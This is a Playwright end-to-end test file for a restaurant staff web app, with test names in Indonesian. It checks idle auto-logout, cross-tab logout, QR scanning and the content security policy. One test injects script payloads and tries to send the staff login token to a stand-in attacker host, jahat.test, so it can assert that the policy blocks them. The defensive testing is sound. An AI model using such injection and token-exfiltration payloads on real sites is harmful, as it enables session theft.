import { createElement } from 'react';
import { renderToStaticMarkup } from 'react-dom/server';
import { expect, test, type Page } from '@playwright/test';
import { QRCodeSVG } from 'qrcode.react';
import { API, branches, fail, ok, seed } from './helpers';

const token = (page: Page) => page.evaluate(() => localStorage.getItem('pesduls_staff_token'));
const NOTICE = 'Kamu keluar otomatis karena app tidak dipakai 30 menit.';
const WARNING = 'Sebentar lagi keluar otomatis.';

async function openAdmin(page: Page) {
    await page.route(`${API}/internal/branches`, (route) => route.fulfill(ok(branches)));
    let logouts = 0;
    await page.route(`${API}/internal/auth/logout`, (route) => {
        logouts++;
        return route.fulfill({ status: 204 });
    });
    return () => logouts;
}

test('admin tidak aktif 30 menit → diperingatkan, lalu keluar', async ({ page }) => {
    await page.clock.install();
    await seed(page, 'super_admin');
    const logouts = await openAdmin(page);
    await page.goto('/admin/usaha');
    await expect(page.getByLabel('Nama usaha')).toBeVisible();

    await page.clock.runFor('29:05');
    await expect(page.getByText(WARNING)).toBeVisible();
    await page.mouse.move(200, 200);
    await expect(page.getByText(WARNING)).toHaveCount(0);
    expect(await token(page)).toBe('t');

    await page.clock.runFor('30:01');
    await expect(page).toHaveURL(/\/pesdul\/login$/);
    await expect(page.getByText(NOTICE)).toBeVisible();
    expect(await token(page)).toBeNull();
    expect(logouts()).toBe(1);
    await page.reload();
    await expect(page.getByRole('heading', { name: 'Masuk' })).toBeVisible();
    await expect(page.getByText(NOTICE)).toHaveCount(0);
});

test('laptop dibuka lagi setelah lewat batas → sentuhan pertama tidak menghidupkan sesi', async ({ page }) => {
    await page.clock.install();
    await seed(page, 'admin');
    await openAdmin(page);
    await page.goto('/admin/akun');
    await expect(page.getByRole('complementary')).toBeVisible();

    // Jam maju tanpa menjalankan pewaktu, seperti laptop yang tidur.
    const now = await page.evaluate(() => Date.now());
    await page.clock.setSystemTime(now + 45 * 60_000);
    await page.mouse.move(150, 150);
    await expect(page.getByText(NOTICE)).toBeVisible();
    expect(await token(page)).toBeNull();
});

test('browser ditutup lalu dibuka lagi setelah lewat batas → harus login', async ({ page }) => {
    await seed(page, 'super_admin');
    await openAdmin(page);
    await page.addInitScript(() => {
        if (sessionStorage.getItem('aged')) return;
        sessionStorage.setItem('aged', '1');
        localStorage.setItem('pesduls_last_active', String(Date.now() - 31 * 60_000));
    });
    await page.goto('/admin/usaha');
    await expect(page.getByText(NOTICE)).toBeVisible();
    expect(await token(page)).toBeNull();
});

test('layar kasir tidak pernah keluar otomatis', async ({ page }) => {
    await page.clock.install();
    await seed(page, 'kasir');
    await page.route(`${API}/internal/cashier/board`, (route) => route.fulfill(ok({ cooking: [], done: [] })));
    await page.goto('/kasir');
    await page.clock.fastForward('05:00:00');
    await page.mouse.move(100, 100);
    await expect(page).toHaveURL(/\/kasir$/);
    expect(await token(page)).toBe('t');
});

test('skrip sisipan dan pengiriman data ke situs lain diblokir', async ({ page }) => {
    await seed(page, 'super_admin');
    await openAdmin(page);
    const outside: string[] = [];
    await page.route('https://jahat.test/**', (route) => {
        outside.push(route.request().url());
        return route.fulfill({ body: 'window.hacked = true', contentType: 'text/javascript' });
    });
    await page.goto('/admin/usaha');
    await expect(page.getByLabel('Nama usaha')).toBeVisible();

    const blocked = await page.evaluate(async () => {
        const violations: string[] = [];
        document.addEventListener('securitypolicyviolation', (event) => violations.push(event.effectiveDirective));
        const holder = document.createElement('div');
        holder.innerHTML = '<img src="/tidak-ada.png" onerror="window.hacked = true">';
        document.body.append(holder);
        for (const setup of [{ textContent: 'window.hacked = true' }, { src: 'https://jahat.test/x.js' }]) document.body.append(Object.assign(document.createElement('script'), setup));
        await fetch(`https://jahat.test/?t=${localStorage.getItem('pesduls_staff_token')}`).catch(() => {});
        new Image().src = 'https://jahat.test/pixel.png';
        await new Promise((resolve) => setTimeout(resolve, 500));
        return violations;
    });
    expect(new Set(blocked)).toEqual(new Set(['script-src-attr', 'script-src-elem', 'connect-src', 'img-src']));
    expect(await page.evaluate(() => 'hacked' in window)).toBe(false);
    expect(outside).toEqual([]);
});

test('kamera membaca QR tanpa mengunduh apa pun dari luar', async ({ page, baseURL }) => {
    await seed(page, 'kasir');
    const outside: string[] = [];
    page.on('request', (request) => {
        if (/^https?:/.test(request.url()) && !request.url().startsWith(baseURL!)) outside.push(request.url());
    });
    let lookup: unknown;
    await page.route(`${API}/internal/orders/lookup`, (route) => {
        lookup = route.request().postDataJSON();
        return route.fulfill(fail(404, 'QR_INVALID'));
    });
    // Kamera tiruan: kanvas yang menampilkan QR.
    await page.addInitScript((svg) => {
        const canvas = Object.assign(document.createElement('canvas'), { width: 640, height: 480 });
        const qr = Object.assign(new Image(), { src: `data:image/svg+xml,${encodeURIComponent(svg)}` });
        setInterval(() => {
            const context = canvas.getContext('2d')!;
            context.fillStyle = '#fff';
            context.fillRect(0, 0, 640, 480);
            if (qr.complete) context.drawImage(qr, 170, 90, 300, 300);
        }, 100);
        navigator.mediaDevices.getUserMedia = async () => canvas.captureStream(10);
    }, renderToStaticMarkup(createElement(QRCodeSVG, { value: 'token-pesanan-123', size: 300, xmlns: 'http://www.w3.org/2000/svg' })));

    await page.goto('/kasir/scan');
    await expect(page.getByText('QR sudah tidak berlaku atau tidak dikenal.')).toBeVisible({ timeout: 15_000 });
    expect(lookup).toEqual({ qr_token: 'token-pesanan-123' });
    expect(outside).toEqual([]);
});

test('formulir menu tanpa foto: gambar bawaan dari BE diganti yang ada di app', async ({ page }) => {
    await seed(page, 'super_admin');
    await page.route(`${API}/internal/branches`, (route) => route.fulfill(ok(branches)));
    await page.route(`${API}/internal/categories`, (route) => route.fulfill(ok([{ id: 1, name: 'Makanan' }])));
    await page.route(`${API}/internal/addon-groups`, (route) => route.fulfill(ok([])));
    await page.route(/\/internal\/menus/, (route) =>
        route.fulfill(ok([{ id: 1, name: 'Soto', has_photo: false, description: null, price: 20000, image_url: 'http://be.test:8000/images/default-menu.svg', category: { id: 1, name: 'Makanan' }, has_spice_level: false, spice_levels: [], is_active: true, is_available: true, stock_remaining: 5, addon_groups: [] }])),
    );
    await page.goto('/admin/menu');
    await page.getByRole('listitem').filter({ hasText: 'Soto' }).getByRole('button', { name: /Ubah|Edit/ }).click();
    await expect(page.getByRole('dialog').locator('img')).toHaveAttribute('src', '/default-menu.svg');
});

test('dua tab tidak aktif 30 menit → keduanya keluar, bukan hanya satu', async ({ page, context }) => {
    await page.clock.install();
    await seed(page, 'super_admin');
    await openAdmin(page);
    await page.goto('/admin/usaha');
    const second = await context.newPage();
    await seed(second, 'super_admin');
    await openAdmin(second);
    await second.goto('/admin/akun');
    await expect(second.getByRole('complementary')).toBeVisible();

    await page.clock.runFor('30:01');
    for (const tab of [page, second]) await expect(tab).toHaveURL(/\/pesdul\/login$/);
});

test('keluar di satu tab → tab lain ikut keluar dan datanya hilang dari layar', async ({ page, context }) => {
    await seed(page, 'super_admin');
    await openAdmin(page);
    await page.goto('/admin/usaha');
    const second = await context.newPage();
    await seed(second, 'super_admin');
    await openAdmin(second);
    await second.goto('/admin/usaha');
    await expect(second.getByLabel('Nama usaha')).toBeVisible();

    await page.getByRole('button', { name: 'Keluar' }).click();
    await expect(second).toHaveURL(/\/login$/);
    await expect(second.getByLabel('Nama usaha')).toHaveCount(0);
});

test('server tidak menjawab saat keluar otomatis → layar tetap langsung dikunci', async ({ page }) => {
    await page.clock.install();
    await seed(page, 'super_admin');
    await openAdmin(page);
    let authorization: string | undefined;
    await page.route(`${API}/internal/auth/logout`, (route) => {
        authorization = route.request().headers().authorization; // sengaja tidak pernah dijawab
    });
    await page.goto('/admin/usaha');
    await expect(page.getByLabel('Nama usaha')).toBeVisible();

    await page.clock.runFor('30:01');
    await expect(page).toHaveURL(/\/pesdul\/login$/);
    expect(await token(page)).toBeNull();
    expect(authorization).toBe('Bearer t');
});
